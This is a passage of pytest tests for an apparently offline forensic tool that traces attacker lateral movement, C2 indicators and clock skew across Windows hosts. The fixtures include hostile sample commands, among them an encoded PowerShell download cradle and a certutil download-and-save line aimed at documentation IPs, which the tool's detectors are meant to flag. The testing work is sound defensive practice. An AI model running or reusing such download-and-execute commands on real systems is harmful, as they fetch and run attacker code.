    def test_keywords_match_word_starts_only(self):
        # "patient" contains "tie" (a shared-indicator keyword); it must not route there
        assert [c.name for c in self._ask("Who is patient zero?").tool_calls] == ["case_overview"]

    def test_answers_cite_hosts_and_the_backing_events(self):
        ans = self._ask("Where else does 203.0.113.45 appear?")
        assert ans.grounded and all(h in ans.text for h in ("WEB-01", "DB-02", "DC-01"))
        ans = self._ask("How did the attacker move between hosts?")
        assert "WEB-01 -> DB-02" in ans.text and "DB-02 -> DC-01" in ans.text
        assert "event 4624" in ans.text

    def test_every_case_answer_is_grounded_in_case_tools(self):
        names = set(case_tool_names())
        for q in ("summarize the case", "anything else?", "Which hosts ran svchost.exe?",
                  "What failed logons were there?", "when did it start", "tell me about WEB-01"):
            ans = self._ask(q)
            assert ans.grounded, q
            assert {c.name for c in ans.tool_calls} <= names, q

    def test_absent_indicator_says_so(self):
        ans = self._ask("Is there any evidence of 198.51.100.200 in the case?")
        assert "does not appear" in ans.text


class TestCaseAgentLoop:
    def test_scripted_model_drives_only_the_case_tools(self):
        case = open_case(CASE)
        scripted = [
            {"tool_calls": [{"function": {"name": "case_find_indicator", "arguments": {"value": C2_IP}}}]},
            {"tool_calls": [{"function": {"name": "case_lateral_movement", "arguments": "{}"}}]},
            {"content": "The C2 is on all three hosts; the attacker moved WEB-01 -> DB-02 -> DC-01."},
        ]
        state = {"i": 0, "tools": None}

        def chat(messages, tools):
            state["tools"] = {t["function"]["name"] for t in tools}
            assert messages[0]["content"] == CASE_SYSTEM
            r = scripted[state["i"]]
            state["i"] += 1
            return r

        ans = run_agent_loop(chat, "where is the C2 and how did they move?", case, "fake:test",
                             dispatch_fn=case_dispatch, specs=case_tool_specs(), system=CASE_SYSTEM)
        assert [t.name for t in ans.tool_calls] == ["case_find_indicator", "case_lateral_movement"]
        assert ans.grounded and ans.tool_calls[0].result["host_count"] == 3
        assert state["tools"] == set(case_tool_names())          # the model only sees case tools

    def test_local_provider_investigate_case(self, monkeypatch):
        case = open_case(CASE)
        prov = LocalOllamaProvider(model="test")
        replies = iter([{"tool_calls": [{"function": {"name": "case_overview", "arguments": {}}}]},
                        {"content": "WEB-01 was the entry."}])
        monkeypatch.setattr(prov, "_chat", lambda messages, tools: next(replies))
        ans = prov.investigate_case("who was first?", case)
        assert [t.name for t in ans.tool_calls] == ["case_overview"] and ans.grounded


class TestCaseAskCli:
    def test_case_ask_answers_across_hosts(self):
        from afa.cli import app
        res = _CliRunner().invoke(app, ["case-ask", "Where else does 203.0.113.45 appear?",
                                        "--packages", CASE])
        assert res.exit_code == 0, res.output
        for h in ("WEB-01", "DB-02", "DC-01"):
            assert h in res.output
        assert "case_find_indicator" in res.output and "air-gapped" in res.output

    def test_case_ask_refuses_cloud_mode(self):
        from afa.cli import app
        res = _CliRunner().invoke(app, ["case-ask", "anything", "--packages", CASE, "--mode", "cloud"])
        assert res.exit_code == 2

    def test_case_tools_lists_the_belt(self):
        from afa.cli import app
        res = _CliRunner().invoke(app, ["case-tools"])
        assert res.exit_code == 0 and "case_find_indicator" in res.output


class TestCaseQaIsAirGapped:
    def test_case_questions_make_no_network_calls(self, monkeypatch):
        import socket

        def refuse(*a, **k):
            raise AssertionError("network call attempted")
        monkeypatch.setattr(socket.socket, "connect", refuse)
        monkeypatch.setattr(socket, "create_connection", refuse)
        case = open_case(CASE)
        for q in ("summarize the case", "Where else does 203.0.113.45 appear?", "How did they move?"):
            assert CaseOfflinePlanner().investigate(q, case).grounded


class TestTerminalRendersEvidenceLiterally:
    def test_bracketed_evidence_is_not_eaten_as_markup(self, capsys):
        # Rich markup used to delete any [lowercase ...] span from answers, e.g. the
        # decoded-command intent labels; evidence text must print exactly as found
        render_terminal(Answer(question="q [red]x", provider="t",
                               text="intent [download_cradle, in_memory_exec] cmd"))
        out = capsys.readouterr().out
        assert "[download_cradle, in_memory_exec]" in out
        assert "[red]x" in out


# ============================================================================
# v2.2 — the next steps on the roadmap: how the attacker moved (lateral method,
# both ends of each logon), host clocks corrected before hosts are compared, and
# the kill chain ordered by real activity time. Each finding is proved present on
# the evidence that shows it AND quiet where that evidence is absent.
# ============================================================================
from afa import timeutil
from afa.clock import clock_info, corrected_evidence
from afa.normalize import image_name
from afa.tools import explicit_credentials, service_installs


def _pkg(pkg_dir, host, files, clock=None, case_id="IR-TEST-02"):
    """A custody-valid package, optionally with a measured clock in its manifest."""
    _write_pkg(pkg_dir, host, files, case_id=case_id)
    if clock is not None:
        m = json.loads((pkg_dir / "manifest.json").read_text())
        m["clock"] = clock
        (pkg_dir / "manifest.json").write_text(json.dumps(m, indent=2))


def _clock(offset, unc=0.01):
    return {"method": "winrm-roundtrip", "reference": "OPS-TEST", "offset_seconds": offset,
            "uncertainty_seconds": unc, "samples": 5, "measured_at": "2026-05-02T12:00:00Z"}


def _ev22(ts, eid, host, **kw):
    """A v2.2 event row with every key present."""
    base = {"ts": ts, "event_id": eid, "channel": "Security", "computer": host, "user": "",
            "process": "", "parent_process": "", "cmdline": "", "dst_ip": "", "detail": "",
            "logon_type": "", "src_ip": "", "src_host": "", "subject_user": "", "target_host": "",
            "target_info": "", "net_address": "", "service_name": ""}
    base.update(kw)
    return base


def _net(local, remote, pid=4, process="System"):
    return {"proto": "tcp", "local": local, "remote": remote, "state": "Established",
            "pid": pid, "process": process}


def _strip_clocks(case_dir):
    for d in case_dir.iterdir():
        m = json.loads((d / "manifest.json").read_text())
        m.pop("clock", None)
        (d / "manifest.json").write_text(json.dumps(m, indent=2))


class TestTimeUtil:
    def test_mixed_precision_and_zones_order_by_instant(self):
        # as text, "09:12:00Z" sorts AFTER "09:12:00.5Z" and "-05:00" sorts by local hour
        vals = ["2026-05-02T09:12:00Z", "2026-05-02T09:12:00.5000000Z",
                "2026-05-02T04:11:59-05:00", "", "garbage"]
        ordered = sorted(vals, key=timeutil.key)
        assert ordered[:3] == ["2026-05-02T04:11:59-05:00", "2026-05-02T09:12:00Z",
                               "2026-05-02T09:12:00.5000000Z"]
        assert timeutil.parse("2026-05-02T09:12:00.1234567Z").microsecond == 123456

    def test_shift_keeps_the_written_form(self):
        assert timeutil.shift("2026-05-02T10:10:07.1234567Z", -3607) == "2026-05-02T09:10:00.1234567Z"
        assert timeutil.shift("2026-05-02T10:10:07Z", -3607) == "2026-05-02T09:10:00Z"
        assert timeutil.shift("not a time", -5) == "not a time"

    def test_finds_timestamps_inside_text(self):
        found = timeutil.find_all("SI-created (2009-07-14T01:14:24Z) precedes FN (2026-05-02T09:13:00.5Z)")
        assert [t for t, _ in found] == ["2009-07-14T01:14:24Z", "2026-05-02T09:13:00.5Z"]


class TestClockCorrection:
    def test_sample_case_corrects_the_skewed_host(self):
        c = correlate_case(CASE)
        web = next(h for h in c["hosts"] if h["host"] == "WEB-01")
        assert web["clock"]["measured"] and web["clock"]["applied_seconds"] == 3607
        assert "1h 00m 07s ahead" in web["clock_text"]
        assert c["entry_ts"] == "2026-05-02T09:10:00Z"            # the download, on the reference clock
        row = next(r for r in c["timeline"] if r["host"] == "WEB-01" and r["event_id"] == 4648)
        assert row["ts"] == "2026-05-02T09:29:58Z" and row["ts_host"] == "2026-05-02T10:30:05Z"
        assert "WEB-01" in c["clock"]["corrected"]
        # both pivots were recorded at both ends, seconds apart on the corrected clocks
        assert sorted(round(p["delta_seconds"]) for p in c["clock"]["pairs"]) == [1, 2]

    def test_without_the_measurement_the_pairs_expose_the_skew(self, tmp_path):
        dst = _copy_case(tmp_path)
        _strip_clocks(dst)
        c = correlate_case(dst)
        assert c["entry_ts"] == "2026-05-02T09:30:00Z"            # uncorrected: the hour is lost
        assert any("No host clock offsets were recorded" in n for n in c["notes"])
        assert any("1h 00m 05s" in n and "disagreed" in n for n in c["notes"])
        # the path itself still holds: DB-02 was reached by PsExec, so the walk goes back to WEB-01
        assert [s["to"] for s in c["pivot_chain"]] == ["WEB-01", "DB-02", "DC-01"]

    def test_unmeasured_host_is_named(self, tmp_path):
        dst = _copy_case(tmp_path)
        m = json.loads((dst / "dc-01" / "manifest.json").read_text())
        m.pop("clock")
        (dst / "dc-01" / "manifest.json").write_text(json.dumps(m, indent=2))
        c = correlate_case(dst)
        assert any("Clock offsets were not recorded for DC-01" in n for n in c["notes"])

    def test_correction_keeps_sub_second_digits_for_the_timestomp_check(self):
        info = clock_info({"clock": _clock(3607.4)})
        assert info["applied_seconds"] == 3607 and abs(info["tolerance_seconds"] - 0.41) < 1e-9
        ev = Evidence(host_name="FS-1", filesystem=[{
            "path": "C:\\Windows\\System32\\drivers\\x.sys", "name": "x.sys",
            "created": "2026-05-02T10:00:00.0000000Z", "modified": "2026-05-02T10:00:00.0000000Z",
            "fn_created": "2026-05-02T10:03:07.8812345Z", "fn_modified": "2026-05-02T10:03:07.8812345Z",
            "mft_modified": "", "size": 1, "is_directory": False, "deleted": False}])
        fixed = corrected_evidence(ev, info)
        assert fixed.filesystem[0]["created"] == "2026-05-02T08:59:53.0000000Z"   # 10:00:00 - 3607 s
        assert fixed.filesystem[0]["fn_created"] == "2026-05-02T09:03:00.8812345Z"
        assert detect_timestomping(fixed)["count"] == detect_timestomping(ev)["count"] == 1

    def test_no_measurement_means_no_change(self):
        ev = Evidence(host_name="X", events=[_ev22("2026-05-02T09:00:00Z", 4688, "X")])
        assert clock_info({})["measured"] is False
        assert corrected_evidence(ev, clock_info({})) is ev

    def test_order_inside_the_clocks_uncertainty_is_flagged_not_asserted(self, tmp_path):
        # A is compromised at 10:00:10 on its clock; the logon A -> B is at 10:00:09 on B's
        # clock. With +/-2 s clocks the order is unknown: kept on the path, marked, noted.
        # Without measured clocks the same times would drop the logon off the path.
        def build(dirname, clock):
            case = tmp_path / dirname
            _pkg(case / "a", "A", {
                "processes.json": [_payload_proc("A", "evil.exe", "2026-05-02T10:00:10Z", "x")],
                "network.json": [_net("192.0.2.51:50000", "198.51.100.7:443", 4100, "evil.exe")]},
                clock=clock)
            logon = _ev22("2026-05-02T10:00:09Z", 4624, "B", user="svc_x", logon_type="3",
                          src_ip="192.0.2.51", src_host="A")
            _pkg(case / "b", "B", {
                "events.json": [logon],
                "processes.json": [_payload_proc("B", "evil.exe", "2026-05-02T10:01:00Z", "svc_x")],
                "network.json": [_net("192.0.2.52:50001", "198.51.100.7:443", 4100, "evil.exe")]},
                clock=clock)
            return correlate_case(case)
        c = build("measured", _clock(0.0, unc=2.0))
        hop = next(s for s in c["pivot_chain"] if s["kind"] == "pivot")
        assert (hop["from"], hop["to"]) == ("A", "B") and hop["order_uncertain"] is True
        assert any("within the clocks' combined uncertainty" in n for n in c["notes"])
        c = build("unmeasured", None)
        assert c["pivot_chain"] == [] or all(s["kind"] != "pivot" for s in c["pivot_chain"])


class TestLateralMethod:
    def setup_method(self):
        self.c = correlate_case(CASE)
        self.hops = {(s["from"], s["to"]): s for s in self.c["pivot_chain"] if s["kind"] == "pivot"}

    def test_psexec_hop_is_explained_from_both_ends(self):
        hop = self.hops[("WEB-01", "DB-02")]
        assert hop["method"] == "remote service execution over SMB (PsExec)"
        assert hop["techniques"] == ["T1021.002", "T1569.002"]
        kinds = [x["kind"] for x in hop["corroboration"]]
        assert kinds == ["explicit_credentials", "service", "process", "process", "network",
                         "valid_account"]
        # the reused account is named: svc_backup is a CORP domain account (T1078.002)
        assert hop["account_scope"]["id"] == "T1078.002" and hop["account_scope"]["scope"] == "domain"
        assert round(hop["source_side"]["delta_seconds"]) == 2          # 4648 two seconds before
        svc = next(x for x in hop["corroboration"] if x["kind"] == "service")
        assert "PSEXESVC" in svc["text"] and "installed by the account that logged on" in svc["text"]
        assert "4697 and 7045" in svc["evidence"]                       # one install, seen twice
        net = next(x for x in hop["corroboration"] if x["kind"] == "network")
        assert "not timestamped" in net["evidence"] and "both hosts" in net["text"]

    def test_winrm_hop(self):
        hop = self.hops[("DB-02", "DC-01")]
        assert hop["method"] == "WinRM (PowerShell remoting)" and hop["techniques"] == ["T1021.006"]
        assert any("wsmprovhost.exe" in x["text"] for x in hop["corroboration"])
        assert any("HTTP/DC-01" in x["text"] for x in hop["corroboration"])

    def test_root_cause_names_each_hops_method(self):
        rc = self.c["root_cause"]
        assert "WEB-01 -> DB-02 by remote service execution over SMB (PsExec)" in rc
        assert "DB-02 -> DC-01 by WinRM (PowerShell remoting)" in rc

    def test_lateral_techniques_join_the_rollup_with_their_pivot(self):
        by_id = {t["id"]: t for t in self.c["attack"]["techniques"]}
        assert by_id["T1021.002"]["hosts"] == ["DB-02"] and by_id["T1021.006"]["hosts"] == ["DC-01"]
        assert any("WEB-01 -> DB-02 as svc_backup" in e for e in by_id["T1021.002"]["evidence"])
        assert "Lateral Movement" in self.c["attack"]["tactics"]

    def test_unconfirmed_attempt_is_a_lead_not_a_pivot(self):
        assert ("WEB-01", "DC-01") not in {(e["source"], e["dest"]) for e in self.c["directed_edges"]}
        lead = next(x for x in self.c["unconfirmed_lateral"] if x["dest"] == "DC-01")
        assert lead["source"] == "WEB-01" and lead["source_compromised"] is True
        assert lead["spn"] == "cifs/DC-01" and lead["tool"] == "PsExec"
        assert "covers this time but records no logon" in lead["reason"]
        assert any("This is a lead, not a pivot" in n for n in self.c["notes"])

    def test_lead_reason_when_the_target_log_was_cleared(self, tmp_path):
        dst = _copy_case(tmp_path)
        _edit_events(dst / "dc-01", lambda ev: ev + [
            _ev22("2026-05-02T09:58:00Z", 1102, "DC-01", detail="The audit log was cleared")])
        c = correlate_case(dst)
        lead = next(x for x in c["unconfirmed_lateral"] if x["dest"] == "DC-01")
        assert "was cleared at 2026-05-02T09:58:00Z" in lead["reason"]

    def test_a_4648_alone_never_makes_a_pivot(self, tmp_path):
        dst = _copy_case(tmp_path)
        _edit_events(dst / "dc-01", lambda ev: [e for e in ev if e["event_id"] != 4624])
        c = correlate_case(dst)
        assert ("DB-02", "DC-01") not in {(e["source"], e["dest"]) for e in c["directed_edges"]}
        assert "DC-01" in c["other_footholds"]
        lead = next(x for x in c["unconfirmed_lateral"] if x["source"] == "DB-02")
        assert lead["dest"] == "DC-01" and lead["source_compromised"]
        # the foothold note points at the lead as the likely route, without asserting it
        assert any("DC-01" in n and "fits a pivot whose logon record is missing" in n for n in c["notes"])

    def test_far_away_4648_is_not_paired_on_measured_clocks(self, tmp_path):
        # DC-01 reached from WEB-01 at 09:50; WEB-01's only 4648 against DC-01 is at 09:35.
        # On measured clocks those are two different logons, not one with a 15-minute skew.
        dst = _copy_case(tmp_path)

        def repoint(ev):
            for e in ev:
                if e["event_id"] == 4624 and e.get("src_host") == "DB-02":
                    e.update(src_host="WEB-01", src_ip=HOST_IP["WEB-01"])
        _edit_events(dst / "dc-01", repoint)
        c = correlate_case(dst)
        hop = next(s for s in c["pivot_chain"] if s["kind"] == "pivot" and s["to"] == "DC-01")
        assert hop["source_side"] is None
        assert not any("disagreed" in n for n in c["notes"])

    def test_bare_logon_stays_unexplained(self, tmp_path):
        case = tmp_path / "bare"
        _pkg(case / "a", "A", {
            "processes.json": [_payload_proc("A", "evil.exe", "2026-05-02T10:00:00Z", "x")],
            "network.json": [_net("192.0.2.61:50000", "198.51.100.8:443", 4100, "evil.exe")]})
        _pkg(case / "b", "B", {"events.json": [_ev22(
            "2026-05-02T10:05:00Z", 4624, "B", user="svc_y", logon_type="3",
            src_ip="192.0.2.61", src_host="A")],
            "network.json": [_net("192.0.2.62:50002", "198.51.100.8:443", 1, "idle")]})
        c = correlate_case(case)
        hop = next(s for s in c["pivot_chain"] if s["kind"] == "pivot")
        assert hop["method"] == "" and hop["corroboration"] == [] and hop["techniques"] == []
        assert "via Network logons" in c["root_cause"]
        assert not {"T1021.001", "T1021.002", "T1021.006", "T1047"} & {
            t["id"] for t in c["attack"]["techniques"]}

    def test_rdp_and_wmi_methods(self, tmp_path):
        case = tmp_path / "rdp-wmi"
        _pkg(case / "a", "A", {
            "processes.json": [_payload_proc("A", "evil.exe", "2026-05-02T10:00:00Z", "x")],
            "network.json": [_net("192.0.2.71:50000", "198.51.100.9:443", 4100, "evil.exe")]})
        _pkg(case / "b", "B", {"events.json": [
            _ev22("2026-05-02T10:05:00Z", 4624, "B", user="svc_r", logon_type="10",
                  src_ip="192.0.2.71", src_host="A")],
            "network.json": [_net("192.0.2.72:3389", "192.0.2.71:50100")]})
        _pkg(case / "c", "C", {"events.json": [
            _ev22("2026-05-02T10:06:00Z", 4624, "C", user="svc_r", logon_type="3",
                  src_ip="192.0.2.71", src_host="A"),
            _ev22("2026-05-02T10:06:02Z", 4688, "C", process="cmd.exe", parent_process="WmiPrvSE.exe",
                  cmdline="cmd.exe /c whoami")],
            "network.json": [_net("192.0.2.73:135", "192.0.2.71:50200")]})
        c = correlate_case(case)
        hops = {s["to"]: s for s in c["pivot_chain"] if s["kind"] == "pivot"}
        assert hops["B"]["method"] == "Remote Desktop (RDP)" and hops["B"]["techniques"] == ["T1021.001"]
        assert hops["C"]["method"] == "WMI remote execution" and hops["C"]["techniques"] == ["T1047"]

    def test_a_case_hosts_own_address_is_never_c2(self, tmp_path):
        dst = _copy_case(tmp_path)
        p = dst / "db-02" / "network.json"
        rows = json.loads(p.read_text())
        rows.append(_net("192.0.2.12:51999", "192.0.2.13:445", 5210, "svchost.exe"))   # dropper -> DC-01 SMB
        p.write_text(json.dumps(rows, indent=2))
        _rehash_manifest(dst / "db-02")
        c = correlate_case(dst)
        assert all(ip not in ("192.0.2.11", "192.0.2.12", "192.0.2.13")
                   for h in c["hosts"] for ip in h["c2"])
        assert [s["value"] for s in c["shared_indicators"]["c2"]] == ["203.0.113.45"]


class TestServiceAndCredentialTools:
    def test_remote_execution_services_are_flagged(self):
        ev = Evidence(host_name="S-1", events=[
            _ev22("2026-05-02T10:00:00Z", 7045, "S-1", channel="System", service_name="PSEXESVC",
                  cmdline="%SystemRoot%\\PSEXESVC.exe", user="LocalSystem"),
            _ev22("2026-05-02T10:01:00Z", 7045, "S-1", channel="System", service_name="BTOBTO",
                  cmdline="%COMSPEC% /Q /c echo cd ^> \\\\127.0.0.1\\C$\\__output 2^>^&1 > %TEMP%\\execute.bat"),
            _ev22("2026-05-02T10:02:00Z", 7045, "S-1", channel="System", service_name="wuauserv",
                  cmdline="C:\\Windows\\system32\\svchost.exe -k netsvcs -p")])
        r = service_installs(ev)
        assert [i["remote_execution"] for i in r["items"]] == ["PsExec", "command shell run as a service", ""]
        ids = {t["id"]: t for t in map_attack(ev)["techniques"]}
        assert ids["T1569.002"]["count"] == 2
        # a remote-execution service is execution, not persistence, and an ordinary one is not counted
        assert "T1543.003" not in ids
        plain = next(o for o in map_attack(ev)["ordinary"] if o["id"] == "T1543.003")
        assert plain["count"] == 1 and "svchost.exe -k netsvcs" in plain["evidence"][0]

    def test_quiet_on_ordinary_services(self):
        ev = Evidence(host_name="S-2", events=[
            _ev22("2026-05-02T10:02:00Z", 7045, "S-2", channel="System", service_name="Spooler",
                  cmdline="C:\\Windows\\System32\\spoolsv.exe")])
        assert service_installs(ev)["remote_execution_count"] == 0
        assert "T1569.002" not in {t["id"] for t in map_attack(ev)["techniques"]}

    def test_service_command_line_is_decoded_like_any_other(self):
        enc = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.5/a')"
                               .encode("utf-16-le")).decode()
        ev = Evidence(host_name="S-3", events=[_ev22(
            "2026-05-02T10:00:00Z", 7045, "S-3", channel="System", service_name="a7f3",
            cmdline=f"%COMSPEC% /b /c start /b /min powershell -nop -w hidden -encodedcommand {enc}")])
        item = analyze_command_intent(ev)["items"][0]
        assert item["source"] == "event 7045" and "download_cradle" in item["intent"]
        assert service_installs(ev)["items"][0]["remote_execution"] == "command shell run as a service"

    def test_explicit_credentials_split_remote_from_local(self):
        ev = Evidence(host_name="W-1", events=[
            _ev22("2026-05-02T10:00:00Z", 4648, "W-1", user="svc_x", subject_user="jdoe",
                  target_host="DB-09", target_info="cifs/DB-09", process="PsExec.exe",
                  cmdline="C:\\Users\\Public\\PsExec.exe"),
            _ev22("2026-05-02T10:01:00Z", 4648, "W-1", user="admin", subject_user="jdoe",
                  target_host="localhost", target_info="localhost", process="consent.exe")])
        r = explicit_credentials(ev)
        assert r["count"] == 2 and r["remote_count"] == 1
        assert r["remote"][0]["target_host"] == "DB-09" and r["remote"][0]["image"].endswith("PsExec.exe")

    def test_planner_routes_to_the_new_tools(self):
        ev, _ = load_package(f"{CASE}/db-02")
        a = OfflinePlanner().investigate("What services were installed? Any PsExec?", ev)
        assert a.tool_calls[0].name == "service_installs" and "PSEXESVC" in a.text and "PsExec" in a.text
        a = OfflinePlanner().investigate("Were explicit credentials used to reach another host?", ev)
        assert a.tool_calls[0].name == "explicit_credentials" and "DC-01" in a.text

    def test_certutil_split_switch_is_not_powershell_obfuscation(self):
        r = analyze_command_intent(_ev_cmd(
            "certutil.exe -urlcache -split -f http://198.51.100.23/p.exe C:\\Users\\Public\\p.exe"))
        assert all("T1027" not in i["techniques"] for i in r["items"])
        r = analyze_command_intent(_ev_cmd("powershell -c \"$a = ('ie','x') -join ''; & $a\"",
                                           process="powershell.exe"))
        assert any("char-array / join-split reassembly" in i["obfuscation"] for i in r["items"])

    def test_image_name(self):
        assert image_name('"C:\\Program Files\\App X\\svc.exe" -run') == "svc.exe"
        assert image_name("C:\\Program Files\\App X\\svc.exe -run") == "svc.exe"
        assert image_name("%COMSPEC% /Q /c whoami") == "cmd.exe"
        assert image_name("%SystemRoot%\\PSEXESVC.exe") == "PSEXESVC.exe"


class TestIngestV22Fields:
    def test_winevent_json_4648_7045_and_4624_accounts(self, tmp_path):
        rows = [
            {"Id": 4648, "TimeCreated": "2026-05-02T09:29:58Z", "MachineName": "WEB-01",
             "LogName": "Security", "Message": (
                 "A logon was attempted using explicit credentials.\r\n\r\nSubject:\r\n"
                 "\tSecurity ID:\t\tS-1-5-21-1\r\n\tAccount Name:\t\tjdoe\r\n\tAccount Domain:\t\tWEB-01\r\n"
                 "\r\nAccount Whose Credentials Were Used:\r\n\tAccount Name:\t\tsvc_backup\r\n"
                 "\tAccount Domain:\t\tWEB-01\r\n\r\nTarget Server:\r\n\tTarget Server Name:\tDB-02\r\n"
                 "\tAdditional Information:\tcifs/DB-02\r\n\r\nProcess Information:\r\n"
                 "\tProcess ID:\t\t0x1a2b\r\n\tProcess Name:\t\tC:\\Users\\Public\\PsExec.exe\r\n\r\n"
                 "Network Information:\r\n\tNetwork Address:\t192.0.2.12\r\n\tPort:\t\t\t445\r\n")},
            {"Id": 7045, "TimeCreated": "2026-05-02T09:30:02Z", "MachineName": "DB-02",
             "LogName": "System", "Message": (
                 "A service was installed in the system.\r\n\r\nService Name:  PSEXESVC\r\n"
                 "Service File Name:  %SystemRoot%\\PSEXESVC.exe\r\nService Type:  user mode service\r\n"
                 "Service Start Type:  demand start\r\nService Account:  LocalSystem")},
            {"Id": 4624, "TimeCreated": "2026-05-02T09:30:00Z", "MachineName": "DB-02",
             "LogName": "Security", "Message": (
                 "An account was successfully logged on.\r\n\r\nSubject:\r\n\tAccount Name:\t\t-\r\n\r\n"
                 "Logon Information:\r\n\tLogon Type:\t\t3\r\n\r\nNew Logon:\r\n\tAccount Name:\t\tsvc_backup\r\n"
                 "\r\nNetwork Information:\r\n\tWorkstation Name:\tWEB-01\r\n"
                 "\tSource Network Address:\t192.0.2.11\r\n")},
        ]
        p = tmp_path / "winevents.json"
        p.write_text(json.dumps(rows))
        e4648, e7045, e4624 = normalize_events(p)
        assert (e4648["user"], e4648["subject_user"], e4648["target_host"], e4648["target_info"]) == \
               ("svc_backup", "jdoe", "DB-02", "cifs/DB-02")
        assert e4648["process"] == "PsExec.exe" and e4648["net_address"] == "192.0.2.12"
        assert e4648["src_ip"] == ""                       # not a logon source
        assert (e7045["service_name"], e7045["cmdline"], e7045["process"], e7045["user"]) == \
               ("PSEXESVC", "%SystemRoot%\\PSEXESVC.exe", "PSEXESVC.exe", "LocalSystem")
        assert e4624["user"] == "svc_backup"               # the logon's account, not the subject '-'
        assert (e4624["src_ip"], e4624["src_host"], e4624["logon_type"]) == ("192.0.2.11", "WEB-01", "3")

    def test_csv_4648_address_is_not_a_logon_source(self, tmp_path):
        p = tmp_path / "ev.csv"
        p.write_text("TimeCreated,EventID,Computer,TargetUserName,SubjectUserName,TargetServerName,"
                     "TargetInfo,ProcessName,IpAddress\n"
                     "2026-05-02T09:29:58Z,4648,WEB-01,svc_backup,jdoe,DB-02,cifs/DB-02,"
                     "C:\\Users\\Public\\PsExec.exe,192.0.2.12\n")
        (e,) = normalize_events(p)
        assert (e["net_address"], e["src_ip"], e["target_host"], e["user"]) == \
               ("192.0.2.12", "", "DB-02", "svc_backup")


class TestRootCauseLateralOrigin:
    def test_psexec_and_winrm_origins_mean_the_host_was_reached(self):
        for pkg, word in (("db-02", "PsExec"), ("dc-01", "WinRM")):
            ev, _ = load_package(f"{CASE}/{pkg}")
            recon = build_reconstruction(ev)
            assert recon["root_cause_lateral"] is True and word in recon["root_cause"]
        ev, _ = load_package(f"{CASE}/web-01")
        assert build_reconstruction(ev)["root_cause_lateral"] is False

    def test_exited_parent_does_not_hide_the_logged_one(self):
        # the dropper's live parent pid is gone; the 4688 still names wsmprovhost.exe
        ev, _ = load_package(f"{CASE}/dc-01")
        assert "launched by wsmprovhost.exe" in build_reconstruction(ev)["root_cause"]


class TestCollector:
    """The v2.3 collector: its event targets, its new fields, and its clock measurement.
    The behavior of its event-parsing functions is checked for real in test_collector_functions
    below, which runs them under PowerShell against mock events."""
    PS = Path("collector/Invoke-AfaCollect.ps1")

    def test_targets_cover_the_source_side_and_the_new_methods(self):
        text = self.PS.read_text(encoding="utf-8")
        # every event ID the analyzer reads is a collection target, one log each
        for pair in ("Log='Security'; Id=4648", "Log='Security'; Id=4697", "Log='Security'; Id=4624",
                     "Log='Security'; Id=4625", "Log='Security'; Id=4698", "Log='Security'; Id=4699",
                     "Log='System'; Id=7045", "Id=4104"):
            assert pair in text
        assert "TerminalServices-RDPClient/Operational'; Id=1024" in text   # RDP source side
        assert "TerminalServices-RDPClient/Operational'; Id=1029" in text   # the user-name hash
        # Sysmon targets, read only when the channel exists, each tagged Sysmon=$true
        assert "$SysmonChannel; Id=8" in text and "$SysmonChannel; Id=7" in text
        assert "$SysmonChannel; Id=10" in text and "$SysmonChannel; Id=25" in text
        assert "Sysmon=$true" in text
        assert "$CollectorVersion = '2.17.0'" in text

    def test_records_the_new_fields(self):
        text = self.PS.read_text(encoding="utf-8")
        for field in ("subject_user =", "target_host =", "target_info =", "net_address =",
                      "service_name =", "target_domain =", "auth_package =", "logon_process =",
                      "logon_id =", "subject_logon_id =", "task_name =", "client_process_id =",
                      "rpc_locality =", "account_hash ="):
            assert field in text

    def test_reads_the_event_not_the_switch_value(self):
        # the conversion reads the event through $evt / $d (its EventData map), never $_
        text = self.PS.read_text(encoding="utf-8")
        start = text.index("function ConvertTo-AfaEvent")
        body = text[start:text.index("function Get-ComboKey")]
        assert "switch ($eid)" in body
        assert re.findall(r"\$_\.", body) == []        # no bare $_ field access in the switch
        assert "$evt.TimeCreated.ToUniversalTime" in body

    def test_busy_hosts_window_and_per_id_cap(self):
        text = self.PS.read_text(encoding="utf-8")
        # one event ID at a time, read back over the window, newest first then a second pass
        assert "function Read-AfaEvents" in text
        assert "ReverseDirection" in text and "EventRecordID <" in text
        assert "first_of_combination" in text and "repeats_not_kept" in text
        # built-in and computer accounts are filtered, not counted as logons
        assert "Data[@Name='TargetUserSid']!='$_'" in text and "'S-1-5-18'" in text
        assert "ComputerAccountIdx" in text
        # coverage is written as its own artifact
        assert "coverage.json" in text

    def test_records_the_clock_in_the_manifest(self):
        text = self.PS.read_text(encoding="utf-8")
        assert "clock = $clock" in text and "Measure-ClockOffset -Session $session" in text
        assert "Measure-SntpOffset -Server $TimeReference" in text
        assert "offset_seconds" in text and "uncertainty_seconds" in text

    def test_records_who_collected_and_the_host_domain(self):
        text = self.PS.read_text(encoding="utf-8")
        assert "collection = $collection" in text and "workstation_ips" in text
        assert "domain_joined" in text and "netbios_domain" in text and "domain_role" in text


@pytest.mark.skipif(shutil.which("pwsh") is None and shutil.which("powershell") is None,
                    reason="no PowerShell available to run the collector's own functions")
def test_collector_functions():
    """Run the collector's event-parsing functions under PowerShell against mock events."""
    import subprocess
    exe = shutil.which("pwsh") or shutil.which("powershell")
    script = Path("tests/collector_functions.ps1").resolve()
    out = subprocess.run([exe, "-NoLogo", "-NoProfile", "-File", str(script)],
                         capture_output=True, text=True, timeout=180)
    assert out.returncode == 0, f"collector function checks failed:\n{out.stdout}\n{out.stderr}"
    assert "FAIL" not in out.stdout, out.stdout


class TestConsoleCaseMode:
    def setup_method(self):
        self.c = TestClient(create_app({"packages": CASE}))

    def test_mode_and_campaign(self):
        m = self.c.get("/api/mode").json()
        assert m["mode"] == "case" and m["entry_host"] == "WEB-01" and len(m["hosts"]) == 3
        camp = self.c.get("/api/campaign").json()
        assert camp["entry_host"] == "WEB-01" and "<svg" in camp["graph_svg"]
        assert "PsExec" in camp["graph_svg"] and "WinRM" in camp["graph_svg"]   # edge labels name the method
        hops = [s for s in camp["pivot_chain"] if s["kind"] == "pivot"]
        assert [h["method"] for h in hops] == ["remote service execution over SMB (PsExec)",
                                               "WinRM (PowerShell remoting)"]
        assert camp["clock"]["corrected"] == ["WEB-01"]

    def test_each_host_has_its_own_pages_on_the_case_clock(self):
        db = self.c.get("/api/host/db-02").json()                 # case-insensitive
        assert db["host"] == "DB-02" and db["corrected"] is False
        assert db["artifacts"]["service_installs"][0]["remote_execution"] == "PsExec"
        assert db["rootcause"]["root_cause_lateral"] is True
        web = self.c.get("/api/host/WEB-01").json()
        assert web["corrected"] is True and "1h 00m 07s ahead" in web["clock_text"]
        ev = next(e for e in web["artifacts"]["events"] if e["event_id"] == 4648
